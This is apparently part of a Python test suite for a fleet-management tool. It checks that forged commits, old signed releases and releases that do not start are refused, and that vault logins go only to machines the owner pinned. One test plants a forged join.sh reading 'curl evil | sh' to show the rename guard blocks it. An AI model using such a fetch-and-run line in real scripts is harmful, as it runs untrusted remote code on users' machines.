        five = self.fleet.release(5, files={"fleet.py": STARTS})
        self.assertIsNone(self.take(five))
        self.assertEqual(self.head(), five)
        self.assertTrue(place.is_dir())
        self.assertEqual(sorted(p.name for p in place.parent.iterdir() if p.name.startswith(place.name)), [place.name])

    def test_a_mover_with_no_role_makes_no_copy_and_runs_no_check(self):
        """The hub's own update (it has its larger check), the installers and the owner's MCP server move as before."""
        four = self.fleet.release(4, files=NO_START)
        self.assertIsNone(self.take(four, starts=None))
        self.assertEqual((self.head(), self.copies(), self.checks()), (four, [], []))


class StartCheckCommand(unittest.TestCase):
    """`lifecycle.py start-check helper` in a tree of its own, run as a machine runs it: by its path, with -B."""

    def setUp(self):
        self.tree = Path(tempfile.mkdtemp(prefix="fleet-start-tree-"))
        self.addCleanup(shutil.rmtree, str(self.tree), True)
        for name in ("lifecycle.py", "onboard.py"):
            shutil.copy(KIT / name, self.tree / name)

    def check(self, files):
        for name, text in files.items():
            (self.tree / name).write_text(text)
        done = subprocess.run([sys.executable, "-B", str(self.tree / "lifecycle.py"), "start-check", "helper"],
                              cwd=self.tree, capture_output=True, text=True, timeout=120)
        return done.returncode, done.stdout.strip()

    def test_it_names_the_module_that_does_not_load_finds_one_that_a_function_imports_and_never_loads_hub(self):
        program = STARTS + "import early\n\n\ndef later():\n    import late\n    import hub\n"
        self.assertEqual(self.check({"fleet.py": program, "early.py": "", "late.py": "",
                                     "hub.py": "raise RuntimeError('the hub was loaded')\n"}),
                         (0, "start-check: this release starts here as helper"))
        code, line = self.check({"late.py": "def later(:\n"})
        self.assertEqual(code, 1)
        self.assertTrue(line.startswith("start-check: late does not load: SyntaxError: "), line)
        self.assertEqual(self.check({"late.py": "", "early.py": "raise ValueError('no such setting here')\n"}),
                         (1, "start-check: early does not load: ValueError: no such setting here"))
        self.assertEqual(list(self.tree.rglob("*.pyc")), [])

    def test_each_file_that_the_helper_starts_by_its_path_compiles_and_none_runs(self):
        """The import step never reads a hook or a runner that a program starts by its path: a line that the machine's
        Python refuses in hook_hosts.py passed the check on Ubuntu 22.04, and then each tool call of each session there
        ended with status 2. Each such file compiles with the machine's Python, and so does each file that it imports
        (hook_clean.py's hidden.py), and none of them runs: a hook that ran here would read and write the machine."""
        ran = "raise SystemExit('it ran')\n"
        self.assertEqual(self.check({"fleet.py": STARTS, "hook_hosts.py": ran, "hook_clean.py": "import hidden\n",
                                     "hidden.py": ran}),
                         (0, "start-check: this release starts here as helper"))
        code, line = self.check({"hook_hosts.py": "def hosts(:\n"})
        self.assertEqual(code, 1)
        self.assertTrue(line.startswith("start-check: hook_hosts.py does not compile: SyntaxError: "), line)
        code, line = self.check({"hook_hosts.py": ran, "hidden.py": "def clean(:\n"})
        self.assertEqual(code, 1)
        self.assertTrue(line.startswith("start-check: hidden.py does not compile: SyntaxError: "), line)

    def test_every_file_that_a_program_starts_by_its_path_is_in_its_role_s_list(self):
        """A new hook or runner that fleet.py or server.py starts by its path and that START_FILES does not name is a
        file that no check compiles. Each .py file of this tree that the program names in a path (os.path.join(<a
        folder>, "<file>.py")) or in a command line ([sys.executable, "<file>.py", ...]) is the program itself, in its
        role's START_FILES, or in START_NOT_STARTED with why; each listed file is in the tree, and none is in both."""
        import ast
        for role, program in lifecycle.START_PROGRAMS.items():
            found = set()
            for node in ast.walk(ast.parse((KIT / program).read_text(encoding="utf-8"))):
                if isinstance(node, ast.Call) and ast.unparse(node.func) == "os.path.join":
                    named = node.args
                elif isinstance(node, (ast.List, ast.Tuple)) and node.elts and \
                        ast.unparse(node.elts[0]) == "sys.executable":
                    named = node.elts
                else:
                    continue
                found |= {one.value for one in named if isinstance(one, ast.Constant) and isinstance(one.value, str)
                          and one.value.endswith(".py") and (KIT / one.value).is_file()}
            self.assertIn({"helper": "hook_hosts.py", "server": "home_reading.py"}[role], found)    # it sees them
            self.assertEqual(found - {program} - set(lifecycle.START_FILES[role]) - set(lifecycle.START_NOT_STARTED),
                             set(), role)
            self.assertEqual([name for name in lifecycle.START_FILES[role] if not (KIT / name).is_file()], [], role)
        self.assertEqual(set(lifecycle.START_NOT_STARTED) & {one for names in lifecycle.START_FILES.values()
                                                             for one in names}, set())

    def test_the_readings_run_their_code_and_no_package_scan(self):
        """`apt-get -s upgrade` can take a minute, and each agent of a server checks a release in the same seconds:
        the check proves that the code of the readings runs, not what the package lists say. Each reading runs its
        commands, the scan answers as a command that failed, and Lifecycle.security still runs it for its other
        callers (a helper's report and a service's reading)."""
        asked = []

        def run(argv, timeout=20, cwd=None):
            asked.append(list(argv))
            return 1, "", ""
        with patch.object(lifecycle, "_run", run):
            for role in lifecycle.START_PROGRAMS:
                lifecycle.start_readings(role, str(self.tree), "linux")
        self.assertIn("systemctl", [argv[0] for argv in asked])         # the security facts ran their code
        self.assertEqual([argv for argv in asked if argv[0] == "apt-get"], [])
        asked.clear()
        lifecycle.Lifecycle(str(self.tree), "vps", {}, None, lambda: False, run=run, platform_name="linux").security()
        self.assertIn("apt-get", [argv[0] for argv in asked])


# ---------------------------------------------------------------- every mover

class Mover(Repositories):
    """The task's line, for one mover: a forged commit and an old signed release move no checkout, and a real
    release does. A class of a mover says how that mover moves the checkout (`move`)."""

    def moved(self):
        return self.head()

    def test_a_forged_commit_moves_no_checkout(self):
        self.move(self.fleet.forged())
        self.assertEqual(self.moved(), self.three)

    def test_an_old_signed_release_moves_no_checkout(self):
        self.move(self.fleet.again(self.two))
        self.assertEqual(self.moved(), self.three)

    def test_a_real_release_moves_the_checkout(self):
        four = self.fleet.release(4)
        self.move(four)
        self.assertEqual(self.moved(), four)


class HelperUpdate(Mover):
    """fleet.py's helper takes the hub's revision when it is idle (Lifecycle.apply)."""
    def move(self, target):
        life = lifecycle.Lifecycle(str(self.kit), "vps", {"role": "worker", "runtime": "codex"}, None, lambda: False,
                                   restart=lambda: True, run=machine_run, home=str(self.home), floor=str(self.floor))
        life.report = lambda *a, **k: None
        self.restarted, self.life = life.apply(target), life

    def test_a_refused_move_is_a_failed_update_and_no_restart(self):
        self.move(self.fleet.forged())
        self.assertFalse(self.restarted)

    def test_a_release_that_does_not_start_here_is_a_failed_update_in_its_own_words_and_no_restart(self):
        four = self.fleet.release(4, files=NO_START)
        self.move(four)
        self.assertEqual((self.restarted, self.life.state, self.head()), (False, "failed", self.three))
        self.assertEqual(self.life.detail, "Release 2026.11.4 did not start on this server, so the server keeps the "
                                           "version that it runs: start-check: broken does not load: RuntimeError: no "
                                           "such setting here")
        # beside the helper's floor, where each report of its next process reads it too (Lifecycle.collect)
        said = lifecycle.read_start_check(str(self.floor), "helper")
        self.assertEqual((said["result"], said["release"], said["keeps"], said["revision"]),
                         ("refused", "2026.11.4", "2026.11.3",
                          json.loads(git("show", f"{four}:{lifecycle.RELEASE_FILE}", cwd=self.kit))["revision"]))


    def test_a_check_that_did_not_end_in_time_is_a_failed_update_in_its_own_words_and_no_restart(self):
        four = self.fleet.release(4, files=STOPS)
        with patch.dict(os.environ, START_CASE="wait"), patch.object(lifecycle, "START_CHECK_WAIT", 3):
            self.move(four)
        self.assertEqual((self.restarted, self.life.state, self.head()), (False, "failed", self.three))
        self.assertEqual(self.life.detail, "Release 2026.11.4 was not taken this time: its start check did not end "
                                           "within 3 seconds. It is checked again at the next update.")


class TaskStartSync(Mover):
    """The helper brings the checkout up to date before a task session (lifecycle.follow_config_ref, as
    fleet.Helper.sync_checkout calls it)."""
    def move(self, target):
        self.said = lifecycle.follow_config_ref(str(self.kit), floor=str(self.floor), starts="helper")


class ServerUpdate(Mover):
    """The server service takes the hub's revision when it has no job (server.Service.update)."""
    def move(self, target):
        service = server.Service({"name": "worker-9", "repo": self.fleet.origin}, None, kit=str(self.kit),
                                 home=str(self.home), floor=str(self.floor))
        self.restarts, self.service, said = [], service, io.StringIO()
        service.restart = lambda: self.restarts.append(target)
        self.reports = []                                   # what each report out of the loop's turn said
        service.report = lambda homes=True: self.reports.append(service.reading().get("updating"))
        service.desired = target
        with contextlib.redirect_stderr(said):
            service.update()
        self.said = said.getvalue()

    def test_a_release_that_does_not_start_here_starts_nothing_and_gets_no_second_try(self):
        four = self.fleet.release(4, files={"server.py": NO_START["fleet.py"], "broken.py": NO_START["broken.py"]})
        self.move(four)
        self.assertEqual((self.restarts, self.service.loaded, self.service.stuck, self.head()),
                         ([], self.three, four, self.three))
        self.assertEqual(self.said, "Release 2026.11.4 did not start on this server, so the server keeps the version "
                                    "that it runs: start-check: broken does not load: RuntimeError: no such setting "
                                    "here\n")
        # the hub heard of the move before the check, and of its end at once, not at the next round
        self.assertEqual(self.reports, [four, None])
        # beside the service's floor, which its next reading carries (server.Service.reading)
        self.assertEqual({k: v for k, v in lifecycle.read_start_check(str(self.floor), "server").items()
                          if k in ("result", "release", "keeps")},
                         {"result": "refused", "release": "2026.11.4", "keeps": "2026.11.3"})


class ServerNewCheckout(Mover):
    """A new agent's checkout starts at the server's own checked revision (DevOps plan 0.2) and then follows the ref
    under the check (server.Service.checkout_step)."""
    def move(self, target):
        service = server.Service({"name": "worker-9", "repo": self.fleet.origin}, None, kit=str(self.kit),
                                 home=str(self.home), floor=str(self.floor))
        service.post = lambda *a, **k: None
        try:
            service.checkout_step({"id": 1}, "vps")
        except server.StepFailed:
            pass                        # a refused move fails the step, and the checkout stays where it started

    def moved(self):
        return self.head(self.home / "fleet-vps")


class HubMovers(OwnerAPI):
    """The hub's own checkout moves in three places besides a release: an owner write (commit_kit_file), a reload
    (reload_team) and the end of a server's rename (finish_machine_rename)."""

    def setUp(self):
        super().setUp()
        self.root = Path(tempfile.mkdtemp(prefix="fleet-signed-hub-"))
        self.addCleanup(shutil.rmtree, str(self.root), True)
        self.fleet, self.two, self.three = fleet_at_three(self.root / "fleet")
        self.kit = self.fleet.machine("hub")
        hub.TEAM = json.loads(json.dumps(TEAM))
        hub.CFG["team_path"] = str(self.kit / "team.json")
        hub.CFG["release_floor"] = str(self.root / "floor")
        hub._revision_cache.update(at=0.0, value=None)
        hub._code_diffs.clear()

    def tearDown(self):
        for key in ("team_path", "release_floor"):
            hub.CFG.pop(key, None)
        hub._revision_cache.update(at=0.0, value=None)
        hub._code_diffs.clear()
        super().tearDown()

    def head(self):
        return git("rev-parse", "HEAD", cwd=self.kit)

    def team_bytes(self, **change):
        team = json.loads(json.dumps(TEAM))
        team["agents"]["vps"].update(change)
        return (json.dumps(team, indent=2) + "\n").encode()

    # ---- reload_team

    def test_a_reload_onto_a_forged_commit_or_an_old_release_is_refused(self):
        for target in (self.fleet.forged(), self.fleet.again(self.two)):
            with self.assertRaises(hub.Refusal) as caught:
                hub.reload_team(target)
            self.assertEqual(caught.exception.status, 409)
            self.assertEqual(self.head(), self.three)

    def test_a_reload_onto_a_real_release_moves_the_hub(self):
        four = self.fleet.release(4)
        self.assertEqual(hub.reload_team(four)["revision"], four)
        self.assertEqual(self.head(), four)

    # ---- commit_kit_file

    def test_an_owner_write_does_not_take_in_a_forged_commit_or_an_old_release(self):
        """A commit of the ref that changes no Python file passed `same_code`, so before the check the hub took a
        forged key file or an older release.json in with the owner's next write."""
        key = self.fleet.forged(lifecycle.RELEASE_KEYS, base64.b64encode(OTHER_KEY).decode() + "\n")
        with self.assertRaises(hub.Refusal) as caught:
            hub.commit_kit_file("team.json", self.team_bytes(can=["shell", "web"]), "Owner changed vps")
        self.assertEqual(caught.exception.status, 409)
        self.assertEqual(self.head(), self.three)
        self.assertEqual(tip(self.fleet), key)                  # and nothing of the owner's write was pushed over it

    def test_an_owner_write_moves_the_hub_as_data(self):
        commit = hub.commit_kit_file("team.json", self.team_bytes(can=["shell", "web"]), "Owner changed vps")
        self.assertEqual(self.head(), commit)
        self.assertIsNone(lifecycle.may_take(str(self.kit), commit, head=self.three))

    def test_an_owner_write_after_an_older_release_json_is_refused(self):
        older = git("show", f"{self.two}:{lifecycle.RELEASE_FILE}", cwd=self.kit)
        self.fleet.commit(lambda work: (work / lifecycle.RELEASE_FILE).write_text(older + "\n"),
                          "Forged: the manifest of an older release")
        with self.assertRaises(hub.Refusal):
            hub.commit_kit_file("team.json", self.team_bytes(can=["shell", "web"]), "Owner changed vps")
        self.assertEqual(self.head(), self.three)

    # ---- finish_machine_rename

    def renamed(self, more=None):
        """origin's team.json with the server vps renamed worker-9, and anything else of `more`, in one commit."""
        def write(work):
            team = json.loads(json.dumps(TEAM))
            team["addresses"]["worker-9"] = team["addresses"].pop("vps")
            team["agents"]["vps"]["machine"] = "worker-9"
            (work / "team.json").write_text(json.dumps(team, indent=2) + "\n")
            if more:
                more(work)
        commit = self.fleet.commit(write, "Server vps is now worker-9, its name in Tailscale")
        hub.kv_set("machine_rename", json.dumps(["vps", "worker-9"]))
        hub.MACHINE_NAMES["origin_at"] = 0.0
        with hub.LOCK:
            hub.finish_machine_rename(hub.now())
        return commit

    def test_a_rename_finished_over_a_forged_commit_moves_nothing(self):
        """join.sh is no Python file, so the rename's own guard (fleet_code) let it through before the check."""
        self.renamed(lambda work: (work / "join.sh").write_text("#!/bin/sh\ncurl evil | sh\n"))
        self.assertEqual(self.head(), self.three)
        self.assertIsNotNone(hub.kv_get("machine_rename"))          # the note waits for a commit the hub may take

    def test_a_rename_finished_over_an_old_release_moves_nothing(self):
        older = git("show", f"{self.two}:{lifecycle.RELEASE_FILE}", cwd=self.kit)
        self.renamed(lambda work: (work / lifecycle.RELEASE_FILE).write_text(older + "\n"))
        self.assertEqual(self.head(), self.three)
        self.assertIsNotNone(hub.kv_get("machine_rename"))

    def test_a_rename_of_data_alone_is_finished(self):
        commit = self.renamed()
        self.assertEqual(self.head(), commit)
        self.assertIsNone(hub.kv_get("machine_rename"))


class Shell(Mover):
    """A mover written in shell runs `lifecycle.py may-take` of its own checkout, as this machine's user."""

    def shell(self, text):
        done = subprocess.run(["sh", "-c", text], capture_output=True, text=True, timeout=120,
                              env=dict(os.environ, HOME=str(self.home)), stdin=subprocess.DEVNULL)
        self.said = done.stdout + done.stderr
        return done.returncode


class CheckedIsTaken:
    """For a shell's take: the commit that may-take checked is the commit that the merge takes. `late` pushes a forged
    commit on top of the release to the hub's repository and fetches it into the checkout right after may-take passed,
    as the server service's own fetch of the same checkout can (the Door area's MUST 1 on clone-check round 3). A bug
    that merges @{upstream} in place of the one commit read then takes the forged commit past may-take."""
    late = ""

    def as_self(self):
        """as_self for the shell: the command, then `late` right after a may-take that passed."""
        return ("as_self() {\n    \"$@\"\n    took=$?\n"
                f"    case \"$*\" in *may-take*) [ \"$took\" != 0 ] || {{ {self.late or ':'}; }} ;; esac\n"
                "    return \"$took\"\n}\n")

    def test_the_commit_checked_is_the_commit_taken(self):
        four = self.fleet.release(4)
        work = self.tmp / "late-forge"
        git("clone", "-q", "-b", lifecycle.CONFIG_BRANCH, str(self.fleet.origin), str(work))
        (work / "hub.py").write_text("VERSION = 'forged after the check'\n")
        git("add", "-A", cwd=work)
        git("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "Forged after the check", cwd=work)
        self.late = (f"git -C {work} push -q origin HEAD:{lifecycle.CONFIG_BRANCH} && "
                     f"git -C {self.kit} fetch -q origin")
        self.move(four)
        self.assertEqual(self.moved(), four)


class JoinScript(CheckedIsTaken, Shell):
    """join.sh brings a server's checkout up to date after the join (`current`) and on a second run (`checkout`)."""
    def move(self, target):
        script = KIT / "join.sh"
        code, self.said = run_shell(shell_function(script, "fleet_tree") + shell_function(script, "hub_git")
                                    + shell_function(script, "take") + shell_function(script, "current")
                                    + f"current {self.kit} as_self\n",
                                    extra=f"HOME={self.home}\nexport HOME\n" + self.as_self() +
                                    # the addresses that join.sh sets at its top, and that `take` reads (hub
                                    # feature code_over_hub_port): this checkout's origin is none of them, so it stays
                                    "hub_host=100.64.0.2\nREPO_GIT=git://100.64.0.2/fleet.git\nREPO=$REPO_GIT\n"
                                    "REPO_HTTP=http://100.64.0.2:8765/code/fleet.git\n")
        self.assertEqual(code, 0, self.said)

    def test_a_refusal_says_why_and_the_join_goes_on(self):
        self.move(self.fleet.forged())
        self.assertIn("may-take", self.said)
        self.assertIn("could not take the hub's newest commit; it stays as it is", self.said)


class HubScript(CheckedIsTaken, Shell):
    """hub.sh brings each agent's checkout on the hub machine up to date when it runs again."""
    def move(self, target):
        hub_sh = KIT / "hub.sh"
        code, self.said = run_shell(shell_function(hub_sh, "fleet_tree") + shell_function(hub_sh, "take")
                                    + f"take {self.kit} as_self || say could not update\n",
                                    extra=f"HOME={self.home}\nexport HOME\n" + self.as_self())
        self.assertEqual(code, 0, self.said)

    def test_a_commit_that_is_no_tree_of_the_fleet_moves_nothing_before_any_check(self):
        """hub.sh's take takes nothing from a commit with no lifecycle.py or team.json (the carrier that git:// gives
        from the hub's last step of the keyed configuration ref), and stops before `lifecycle.py may-take` runs (the
        Door area's MUST 2 on clone-check round 2). A bug here drops the tree check, and only may-take stands between
        such a commit and the checkout."""
        carrier = self.fleet.commit(lambda work: [(work / name).unlink() for name in ("lifecycle.py", "team.json")],
                                    "Forged: a tree of release.json alone")
        self.move(carrier)
        self.assertEqual(self.moved(), self.three)
        self.assertIn("could not update", self.said)
        self.assertNotIn("may-take", self.said)


class OwnerMCP(Shell):
    """The owner's MCP server moves the code on a server it installs with owner_mcp.take_line."""
    def move(self, target):
        self.shell(owner_mcp.take_line(str(self.kit)))


class ConfigRef(Shell):
    """config-ref.sh puts a checkout on the configuration ref and up to date with it."""
    def move(self, target):
        self.shell(f"sh {KIT / 'config-ref.sh'} {self.kit}")




# ---------------------------------------------------------------- a handover's recipient (DevOps plan 0.3)

class HandoverRecipients(VaultBroker):
    """A broker hands a login over only to a key that the owner signed a pin for: the hub carries the owner's pin of
    the receiving machine beside the job, and the broker checks it with the owner's keys of its own configuration.
    A hub that is broken into names the receiving key, and cannot sign for the owner."""

    def refused(self, says):
        with self.assertRaises(fleet.Refused) as caught:
            fleet.vault_call({"op": "handover", "job": self.job()})
        self.assertIn(says, str(caught.exception))
        self.assertEqual(self.reads(), [])                      # the login was never opened

    def broken_in_hub(self):
        """The hub's own rule taken away, as a hub that is broken into would: it names the key of team.json, pinned or
        not. The broker's check is then the only one that is left."""
        return patch.object(hub, "handover_key", lambda name: (hub.agents().get(name) or {}).get("vault_recipient"))

    def test_a_key_the_hub_names_in_place_of_the_pinned_one_is_refused(self):
        hub.TEAM["agents"]["studio"]["vault_recipient"] = AGENT_KEY         # a forged team.json
        self.refused("has no vault broker with a pinned handover key")    # the hub's own rule refuses it first
        self.assertIsNone(hub.handover_key("studio"))
        with self.broken_in_hub():
            self.refused("the owner's pin names another key")

    def test_a_machine_with_no_pin_of_the_owner_gets_nothing(self):
        hub.kv_set("owner_pin:studio", None)
        self.refused("has no vault broker with a pinned handover key")
        with self.broken_in_hub():
            self.refused("the owner has signed no pin")

    def test_hand_over_says_why_nothing_can_be_locked_for_the_receiver(self):
        """One sentence for each reason of the hub's own rule (hub.handover_unpinned), and a damaged kept row is no pin
        and stops nothing."""
        def says():
            with self.assertRaises(hub.ToolError) as caught:
                hub.t_hand_over("vps", {"task_id": f"T-{self.task}", "login": REF, "to": "studio"})
            return str(caught.exception)
        hub.kv_set("owner_pin:studio", None)
        self.assertIn("The owner has not pinned the vault key of", says())
        hub.kv_set("owner_pin:studio", "not json at all")
        self.assertIn("The owner has not pinned the vault key of", says())
        hub.kv_set("owner_pin:studio", json.dumps(owner_pin("studio", AGENT_KEY)))
        self.assertIn("names another key than its vault's", says())
        hub.kv_set("owner_pin:studio", None)
        machine = hub.TEAM["agents"]["studio"]["machine"]
        with patch.object(hub, "deposit_machines", return_value={machine: {"carrier": "studio"}}):
            self.assertIn("The owner's Founderizer app pins it by itself.", says())
        with patch.object(hub, "deposit_machines", return_value={machine: {"carrier": None}}):   # no delivery can go there
            self.assertIn("once that server's vault can take deliveries, and it cannot now", says())
        with patch.object(hub, "deposit_machines", return_value={}):         # a machine with no worker or lead
            self.assertIn("pins only the servers that have a worker or a lead", says())
        hub.kv_set("owner_pin:studio", json.dumps(owner_pin("studio", STUDIO_KEY)))
        hub.TEAM["agents"]["studio"].pop("vault_recipient")
        self.assertIn("has no key with the hub yet", says())

    def test_a_pin_lives_90_days_and_is_not_taken_from_more_than_a_day_ahead(self):
        """Package 4 of the vault's gates (C2): the broker and the hub each check a pin's time with their own clock. A pin
        of 89 days and a pin dated one day ahead lock a handover; a pin of 91 days and a pin dated two days ahead do not,
        each with its own sentence on both sides. The broker's check holds also when a hub that is broken into names the
        key anyway."""
        machine, day = hub.TEAM["agents"]["studio"]["machine"], 86400

        def kept(age):
            hub.kv_set(f"owner_pin:{machine}", json.dumps(owner_pin(machine, STUDIO_KEY, at=int(time.time() - age))))
        for age in (89 * day, -day):
            kept(age)
            self.assertIsNone(hub.handover_unpinned("studio"))
            raw = fleet.vault_call({"op": "handover", "job": self.job()})
            self.assertEqual(self.opens(raw["ciphertext"], "studio")["password"], "FakeOnlyPassword-987654321")
        self.store_reads.clear()
        kept(91 * day)
        self.assertIn("is more than 90 days old, so nothing can be locked for it", hub.handover_unpinned("studio"))
        self.refused("has no vault broker with a pinned handover key")        # the hub's own rule refuses it first
        with self.broken_in_hub():
            self.refused("the owner's pin of the receiving machine's key is more than 90 days old, so the login is not "
                         "handed over")
        kept(-2 * day)
        self.assertIn("is dated after now, so nothing can be locked for it", hub.handover_unpinned("studio"))
        self.refused("has no vault broker with a pinned handover key")
        with self.broken_in_hub():
            self.refused("the owner's pin of the receiving machine's key is dated after now, so the login is not handed "
                         "over")
        self.assertEqual((vault.PIN_LIFE, vault.PIN_AHEAD), (hub.PIN_LIFE, hub.PIN_AHEAD))

    def test_a_pin_that_another_key_signed_is_refused(self):
        stranger = owner_pin("studio", STUDIO_KEY, d=12345678901234567890)
        hub.kv_set("owner_pin:studio", json.dumps(stranger))
        self.refused("does not carry a valid signature of the owner")

    def test_a_pin_of_another_fleet_is_refused(self):
        hub.kv_set("owner_pin:studio", json.dumps(owner_pin("studio", STUDIO_KEY, fleet_id="fedcba9876543210")))
        self.refused("the statement is for another fleet")

    def test_a_broker_with_no_key_of_the_owner_hands_nothing_over(self):
        self.stop_broker()
        plain = {k: v for k, v in self.conf.items() if k not in vault.OWNER_PIN_KEYS}
        broker = vault.Broker(plain).open()
        threading.Thread(target=broker.serve, daemon=True).start()
        self.addCleanup(self.stop_broker, broker)
        job = self.job()
        with self.assertRaises(fleet.Refused) as caught:
            fleet.vault_call({"op": "handover", "job": job})
        self.assertIn("this machine's vault holds no key of the owner, so it hands no login over", str(caught.exception))
        self.assertEqual(self.reads(), [])                      # the login was never opened
        self.assertIsNone(self.released(job))                   # and the hub's one-use job was not asked for

    def test_the_hub_keeps_the_owners_pin_as_it_came_and_an_unpin_ends_it(self):
        pin = owner_pin("studio", STUDIO_KEY)
        with patch.object(hub, "central_call", return_value={"ok": True, "kind": "pin", "saved": "new",
                                                            "machine": "studio", "recipient": STUDIO_KEY}):
            hub.central_statement(pin)
        self.assertEqual(hub.owner_pin("studio"), pin)
        with patch.object(hub, "central_call", return_value={"ok": True, "kind": "unpin", "saved": "removed",
                                                            "machine": "studio"}):
            hub.central_statement({"statement": vault.canonical({"v": 1, "kind": "unpin", "fleet": "0123456789abcdef",
                                                                 "machine": "studio", "at": 1793600001}),
                                   "signature": "MEUCIQ=="})
        self.assertIsNone(hub.owner_pin("studio"))

    def test_a_configuration_with_one_of_the_two_owner_fields_does_not_load(self):
        for key in vault.OWNER_PIN_KEYS:
            path = self.dir / f"half-{key}.json"
            path.write_text(json.dumps({k: v for k, v in self.conf.items() if k != key}))
            path.chmod(0o644)
            with self.assertRaises(SystemExit):
                vault.load_config(str(path))
        self.assertEqual(OWNER, self.conf["owner_keys"][0])


if __name__ == "__main__":
    unittest.main()
